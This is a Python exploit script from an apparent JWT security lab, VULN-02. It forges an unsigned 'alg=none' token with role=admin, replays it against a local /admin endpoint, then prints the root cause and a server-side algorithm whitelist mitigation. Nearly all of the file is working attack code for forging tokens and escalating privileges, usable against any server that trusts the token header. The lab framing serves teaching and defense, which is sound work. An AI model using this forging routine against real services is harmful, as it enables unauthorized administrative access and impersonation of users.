# =============================================================================
#  jwt-security-lab  —  Exploit: None Algorithm Bypass  (VULN-02)
#  Author : Karim Deghidy
#
#  Targets servers that derive the verification algorithm from the token's own
#  JOSE header ('alg' claim) rather than enforcing a server-side whitelist.
#  By setting alg=none and omitting the signature segment, an attacker can
#  forge arbitrary claims — including privilege escalation to role=admin —
#  without possessing any cryptographic material.
#
#  Mapped to: CWE-347 (Improper Verification of Cryptographic Signature)
#             OWASP API2:2023 — Broken Authentication
#
#  Prerequisites: app.py running on http://127.0.0.1:5000
#  Usage        : python attacks/none_bypass.py
# =============================================================================

import requests
import json
import base64
import sys

TARGET = "http://127.0.0.1:5000"

SEPARATOR = "─" * 60


def b64url_encode(data: dict) -> str:
    """Encode a dict as URL-safe base64 with no padding (RFC 7515 §2)."""
    return base64.urlsafe_b64encode(
        json.dumps(data, separators=(",", ":")).encode()
    ).rstrip(b"=").decode()


def forge_none_token(token: str, escalate_to: str = "admin") -> str:
    """
    Construct a signature-free JWT:
      1. Decode the original payload from the intercepted token.
      2. Overwrite the role claim with the target privilege level.
      3. Re-encode with alg=none and an empty signature segment.
    The resulting token is structurally valid but cryptographically unsigned.
    """
    parts        = token.split(".")
    payload_raw  = parts[1] + "=" * (-len(parts[1]) % 4)
    payload      = json.loads(base64.urlsafe_b64decode(payload_raw))

    print(f"\n[*] Intercepted payload:\n{json.dumps(payload, indent=4)}")

    payload["role"] = escalate_to
    payload["user"] = "attacker"

    forged_header = {"alg": "none", "typ": "JWT"}
    forged_token  = f"{b64url_encode(forged_header)}.{b64url_encode(payload)}."

    print(f"\n[*] Forged payload:\n{json.dumps(payload, indent=4)}")
    print(f"\n[*] Forged token (alg=none, empty signature):\n    {forged_token}\n")
    return forged_token


def main():
    print(f"\n{'=' * 60}")
    print("  VULN-02  |  None Algorithm Bypass  |  Karim Deghidy")
    print(f"{'=' * 60}")

    # Phase 1 — obtain a legitimate low-privilege token
    print("\n[1] Authenticating as unprivileged user to obtain a valid token...")
    resp = requests.post(f"{TARGET}/login", json={"username": "karim", "password": "password1"})
    if resp.status_code != 200:
        print(f"[!] Authentication failed: {resp.text}")
        sys.exit(1)

    token = resp.json()["token"]
    print(f"[+] Token acquired: {token[:50]}...")

    # Phase 2 — confirm access control is enforced on the target endpoint
    print("\n[2] Probing /admin with low-privilege token — expecting 403...")
    resp = requests.get(f"{TARGET}/admin", headers={"Authorization": f"Bearer {token}"})
    print(f"    HTTP {resp.status_code}  →  {resp.json()}")

    # Phase 3 — craft forged token with no signature
    print("\n[3] Constructing forged token (alg=none, role=admin)...")
    forged = forge_none_token(token, escalate_to="admin")

    # Phase 4 — replay forged token against privileged endpoint
    print("[4] Replaying forged token against /admin...")
    resp = requests.get(f"{TARGET}/admin", headers={"Authorization": f"Bearer {forged}"})
    print(f"\n    HTTP {resp.status_code}  →  {json.dumps(resp.json(), indent=4)}")

    if resp.status_code == 200:
        print("\n[!!!] EXPLOIT SUCCESSFUL")
        print("      Server accepted an unsigned token — role=admin granted without credentials.\n")
    else:
        print("\n[-] Exploit blocked — server enforces algorithm whitelist.")

    print(f"\n{SEPARATOR}")
    print("  Root Cause : Server reads 'alg' from the untrusted token header.")
    print("  Mitigation : Whitelist algorithms server-side:")
    print("               jwt.decode(token, secret, algorithms=['HS256'])")
    print(SEPARATOR)


if __name__ == "__main__":
    main()